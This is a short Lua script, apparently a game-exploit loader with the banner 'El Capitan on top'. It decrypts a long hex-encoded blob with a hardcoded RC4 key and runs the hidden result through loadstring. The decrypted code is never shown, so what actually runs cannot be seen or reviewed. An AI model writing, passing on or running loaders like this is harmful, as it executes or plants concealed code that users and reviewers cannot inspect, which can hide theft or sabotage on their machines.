--[[ ⚓ El Capitan on top ]]
local k="112e1fd8fdabec442db5e92d6465f714e7c9fdc9933352761954440ac89a583f"
local d="a1fe4959d5cfdf4f6fabdcf9d054c1753771bd30500b001a92db05a707fe4ec2654b47bdef46ed1cf3771b40b465c9eb8a7c4452e42ad16241ef348f258be8911f2a3b85866932d121062157a71240b23e7a89e833562a894fbeeccbfab1965806cc3988cd1e903f06fc7a5da4882a455eb7ac9a215493ab90733263538ee856158428667051355efa45cc187e284e26e56f06b7f5ecc93b9ac3d3efe06d7bdec4b33124fa0ea8060807051987364684a2fe14e9573bf787bc64ee1bf10166470ea0758ec5c81cca52fcb76ae1b3b9b2be8271f8b7a3d2ab1e9b9ba0c0d1bc7a5e32823ae2ba4037a48817bdafde171dd5ae1225e4c8240524f809ec583bee53d23a7c31f559f0a153ffa0ba3d7443539a444cf4c566ee05530584cc81e3f97b740c06c95b08e29f5f5b341b6ab7f93974663acb360b227cab47737d8409560edd79e271853cc8e54aeafbfa2f2f4a92ac12f272e6067b990f1f19753808fbdd6964c6451eb7ed82444e6c41236712ff368902244245dcdf844b42095e8c10798cfedfafee41019fb165c1c08fdbbc1443ecbf0c261474bc180b005f4de318cf1f6b194cf59fc6aeffdc39b1fe7305ae8397c00afe1f86429d35e644ab67956ae40ebebc33c2dc52ea96da093b9c5226045985ce68654836f70a3186053325636d9bb09329de9b7b6e0acf2967e9ccd83550637cc992ca0f4cf065cd5d0dbaa36f6b58a0065470ee4aa9dd7ceb923625d0061fec1a7916dd353daa8eb322b53256ce81146f54a2f61d082a0877725997510961b818982a9999c9e4b0f56545a94d1f6af662888c3410a5271a4d57f8375c5fd918bb023b03a7ce1145f06a7856993b4fdbf4c24683211feb21579856328b48f47ee177948a"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
